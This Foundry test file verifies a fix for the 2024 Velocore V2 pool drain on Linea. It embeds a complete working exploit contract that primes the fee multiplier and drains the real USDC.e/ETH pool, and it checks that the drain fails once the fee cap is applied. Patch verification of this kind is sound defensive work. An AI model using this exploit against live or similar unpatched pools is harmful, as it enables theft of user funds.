// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Velocore V2 (Linea, June 2024) pool drain.
//
// The fix (patch/fix.diff): ConstantProductPool.velocore__execute() caps the same-block
// escalated withdrawal fee at 100%:
//
//     effectiveFee1e9 = Math.min(effectiveFee1e9 * feeMultiplier / 1e9, 1e9);
//
// With the cap, `1e18 - ((1e18 - k) * effectiveFee1e9) / 1e9` can no longer wrap inside its
// `unchecked` block, so a withdrawal can never be priced as a deposit.
//
// The pool 0xe2c6...E5DB is not verified on Lineascan, but its creator, the verified
// ConstantProductPoolFactory 0xbe6c...9a47, carries the pool's source. patch/build-runtime.py
// compiles that source with the factory's settings, checks it reproduces the deployed runtime
// byte for byte (immutables and metadata aside), then compiles the patched copy
// (patch/src/src/pools/constant-product/ConstantProductPool.sol) and fills in the deployed
// pool's immutables -> patch/runtime/<pool>.hex, which this test etches.
//
// Run offline: _shared/run_poc.sh 2024-06-Velocore_exp --match-path test/Velocore_patch.sol -vv

interface IVelocorePool {
    function velocore__execute(address, bytes32[] calldata tokens, int128[] memory r, bytes calldata data)
        external
        returns (int128[] memory, int128[] memory);
    function feeMultiplier() external view returns (uint128);
    function fee1e9() external view returns (uint32);
    function poolBalances() external view returns (uint256[] memory);
}

struct VelocoreOp {
    bytes32 poolId;
    bytes32[] tokenInformations;
    bytes data;
}

interface IVelocoreVault {
    function execute(bytes32[] memory tokens, int128[] memory deposit, VelocoreOp[] memory ops)
        external
        payable
        returns (int128[] memory);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
}

address constant POOL = 0xe2c67A9B15e9E7FF8A9Cb0dFb8feE5609923E5DB; // USDC.e/ETH VLP (ConstantProductPool)
address constant VAULT = 0x1d0188c4B276A09366D05d6Be06aF61a73bC7535;
address constant USDC_E = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
bytes32 constant USDC_E_B32 = 0x000000000000000000000000176211869ca2b568f2a7d4ee941e073a821ee1ff;
bytes32 constant ETH_B32 = 0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee;
bytes32 constant POOL_B32 = 0x000000000000000000000000e2c67a9b15e9e7ff8a9cb0dfb8fee5609923e5db;

/// The DeFiHackLabs attack from test/Velocore_exp.sol (ContractTest.testExploit), moved into
/// its own contract so it can run against both versions.
contract VelocoreAttacker {
    function prime() public {
        bytes32[] memory tokens = new bytes32[](2);
        tokens[0] = USDC_E_B32;
        tokens[1] = POOL_B32;
        int128[] memory amounts = new int128[](2);
        amounts[0] = 170_141_183_460_469_231_731_687_303_715_884_105_727;
        amounts[1] = 8_616_292_632_827_688;
        IVelocorePool(POOL).velocore__execute(address(this), tokens, amounts, hex"");
        IVelocorePool(POOL).velocore__execute(address(this), tokens, amounts, hex"");
        IVelocorePool(POOL).velocore__execute(address(this), tokens, amounts, hex"");
    }

    function drain() public {
        bytes32[] memory tokenRef = new bytes32[](3);
        tokenRef[0] = USDC_E_B32;
        tokenRef[1] = ETH_B32;
        tokenRef[2] = POOL_B32;
        int128[] memory deposit = new int128[](3);

        VelocoreOp[] memory ops = new VelocoreOp[](4);
        ops[0].poolId = POOL_B32;
        ops[0].tokenInformations = new bytes32[](3);
        ops[0].tokenInformations[0] = 0x00000000000000000000000000000000ffffffffffffffffffffff787406ca5f;
        ops[0].tokenInformations[1] = 0x010100000000000000000000000000007fffffffffffffffffffffffffffffff;
        ops[0].tokenInformations[2] = 0x020100000000000000000000000000007fffffffffffffffffffffffffffffff;
        ops[1].poolId = POOL_B32;
        ops[1].tokenInformations = new bytes32[](3);
        ops[1].tokenInformations[0] = 0x00000000000000000000000000000000fffffffffffffffffffffffd4a0022c4;
        ops[1].tokenInformations[1] = 0x010100000000000000000000000000007fffffffffffffffffffffffffffffff;
        ops[1].tokenInformations[2] = 0x020100000000000000000000000000007fffffffffffffffffffffffffffffff;
        ops[2].poolId = POOL_B32;
        ops[2].tokenInformations = new bytes32[](3);
        ops[2].tokenInformations[0] = 0x00000000000000000000000000000000fffffffffffffffffffffffff21eb904;
        ops[2].tokenInformations[1] = 0x010100000000000000000000000000007fffffffffffffffffffffffffffffff;
        ops[2].tokenInformations[2] = 0x020100000000000000000000000000007fffffffffffffffffffffffffffffff;
        ops[3].poolId = POOL_B32;
        ops[3].tokenInformations = new bytes32[](2);
        ops[3].tokenInformations[0] = 0x00000000000000000000000000000000ffffffffffffffffffffffffffffd8f0;
        ops[3].tokenInformations[1] = 0x020100000000000000000000000000007fffffffffffffffffffffffffffffff;

        IVelocoreVault(VAULT).execute(tokenRef, deposit, ops);
    }

    function run() external {
        prime();
        drain();
    }

    receive() external payable {}
}

contract VelocorePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe2c67a9b15e9e7ff8a9cb0dfb8fee5609923e5db.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8554", 5_079_177 - 1);
        vm.label(POOL, "ConstantProductPool USDC.e/ETH");
        vm.label(VAULT, "Velocore Vault");
        vm.label(USDC_E, "USDC.e");
    }

    function _applyPatch() internal {
        vm.etch(POOL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original pool the attack takes the pool's USDC.e and ETH.
    function test_vulnerable_poolDrained() public {
        VelocoreAttacker attacker = new VelocoreAttacker();
        uint256 vaultUsdc = IERC20Min(USDC_E).balanceOf(VAULT);
        uint256 vaultEth = VAULT.balance;

        attacker.run();

        uint256 gotUsdc = IERC20Min(USDC_E).balanceOf(address(attacker));
        uint256 gotEth = address(attacker).balance;
        emit log_named_decimal_uint("attacker USDC.e", gotUsdc, 6);
        emit log_named_decimal_uint("attacker ETH", gotEth, 18);
        assertEq(gotUsdc, 594_045_206_761, "attacker takes 594,045.21 USDC.e");
        assertGt(gotEth, 155 ether, "attacker takes > 155 ETH");
        assertEq(IERC20Min(USDC_E).balanceOf(VAULT), vaultUsdc - gotUsdc);
        assertEq(VAULT.balance, vaultEth - gotEth);
    }

    /// The same attack against the patched pool: the drain reverts, nothing leaves the Vault.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        VelocoreAttacker attacker = new VelocoreAttacker();
        uint256 vaultUsdc = IERC20Min(USDC_E).balanceOf(VAULT);
        uint256 vaultEth = VAULT.balance;

        // the direct priming calls still go through and still raise feeMultiplier ...
        attacker.prime();
        uint256 mult = IVelocorePool(POOL).feeMultiplier();
        emit log_named_uint("feeMultiplier after priming (1e9 = 1x)", mult);
        assertGt(uint256(IVelocorePool(POOL).fee1e9()) * mult / 1e9, 1e9, "uncapped fee would be > 100%");

        // ... but with the fee capped at 100% the last op no longer mints LP out of nothing: the
        // attacker ends up owing the LP burned for the USDC.e/ETH it took, and has none
        vm.expectRevert(stdError.arithmeticError);
        attacker.drain();

        assertEq(IERC20Min(USDC_E).balanceOf(address(attacker)), 0, "attacker gets no USDC.e");
        assertEq(address(attacker).balance, 0, "attacker gets no ETH");
        assertEq(IERC20Min(USDC_E).balanceOf(VAULT), vaultUsdc, "Vault keeps its USDC.e");
        assertEq(VAULT.balance, vaultEth, "Vault keeps its ETH");
    }

    /// The same-block withdrawal fee still escalates, it is only bounded at 100%. After the
    /// three priming withdrawals (effective fee 278% before the cap), a single-sided withdrawal
    /// of 500,000 USDC.e that asks the pool how much LP to burn (the shape of the attack's last
    /// op): the original pool answers with an LP amount the user RECEIVES (the fee term wrapped),
    /// the patched pool with an amount the user PAYS. A first withdrawal in the block (0.3% fee)
    /// is priced the same by both versions.
    function test_patched_sameBlockWithdrawalPricedCorrectly() public {
        VelocoreAttacker primer = new VelocoreAttacker();
        bytes32[] memory tokens = new bytes32[](2);
        tokens[0] = USDC_E_B32;
        tokens[1] = POOL_B32;
        int128[] memory amounts = new int128[](2);
        amounts[0] = -500_000e6; // 500,000 USDC.e out
        amounts[1] = type(int128).max; // LP: solve for it

        uint256 snap = vm.snapshotState();
        (, int128[] memory firstVuln) = IVelocorePool(POOL).velocore__execute(address(this), tokens, amounts, hex"");
        primer.prime();
        (, int128[] memory vuln) = IVelocorePool(POOL).velocore__execute(address(this), tokens, amounts, hex"");
        emit log_named_int("original: LP owed for 500k USDC.e, 1st withdrawal of the block", firstVuln[1]);
        emit log_named_int("original: LP owed for 500k USDC.e, after the 3 priming withdrawals", vuln[1]);
        assertLt(vuln[1], -1e30, "original: the user is paid ~3.3e36 LP for taking USDC.e");

        vm.revertToState(snap);
        _applyPatch();
        (, int128[] memory firstPatched) = IVelocorePool(POOL).velocore__execute(address(this), tokens, amounts, hex"");
        primer.prime();
        (, int128[] memory patched) = IVelocorePool(POOL).velocore__execute(address(this), tokens, amounts, hex"");
        emit log_named_int("patched: LP owed for 500k USDC.e, 1st withdrawal of the block", firstPatched[1]);
        emit log_named_int("patched: LP owed for 500k USDC.e, after the 3 priming withdrawals", patched[1]);
        assertEq(firstPatched[1], firstVuln[1], "a normal withdrawal is priced as before");
        assertGt(patched[1], 0, "patched: the user pays LP for the withdrawal");
        assertGe(patched[1], firstPatched[1], "and at least as much as without the same-block fee");
    }

    /// An honest swap (1 ETH -> USDC.e through the Vault) gives the same amount on both versions.
    function test_patched_swapStillWorks() public {
        uint256 snap = vm.snapshotState();
        uint256 outVuln = _swapOneEth();
        vm.revertToState(snap);
        _applyPatch();
        uint256 outPatched = _swapOneEth();
        emit log_named_decimal_uint("USDC.e for 1 ETH (original)", outVuln, 6);
        emit log_named_decimal_uint("USDC.e for 1 ETH (patched)", outPatched, 6);
        assertGt(outPatched, 3000e6, "a sane ETH price");
        assertEq(outPatched, outVuln, "patch does not change an ordinary swap");
    }

    function _swapOneEth() internal returns (uint256 received) {
        address user = makeAddr("honest user");
        vm.deal(user, 1 ether);
        bytes32[] memory tokenRef = new bytes32[](2);
        tokenRef[0] = USDC_E_B32;
        tokenRef[1] = ETH_B32;
        int128[] memory deposit = new int128[](2);
        VelocoreOp[] memory ops = new VelocoreOp[](1);
        ops[0].poolId = POOL_B32;
        ops[0].tokenInformations = new bytes32[](2);
        // USDC.e: "at most" (solve for the amount out)
        ops[0].tokenInformations[0] = bytes32((uint256(0x0001) << 240) | uint256(uint128(type(int128).max)));
        // ETH: exactly 1 ETH in
        ops[0].tokenInformations[1] = bytes32((uint256(0x01) << 248) | uint256(uint128(int128(1 ether))));
        vm.prank(user);
        IVelocoreVault(VAULT).execute{value: 1 ether}(tokenRef, deposit, ops);
        received = IERC20Min(USDC_E).balanceOf(user);
        assertEq(user.balance, 0, "the whole 1 ETH was swapped");
    }

    receive() external payable {}
}
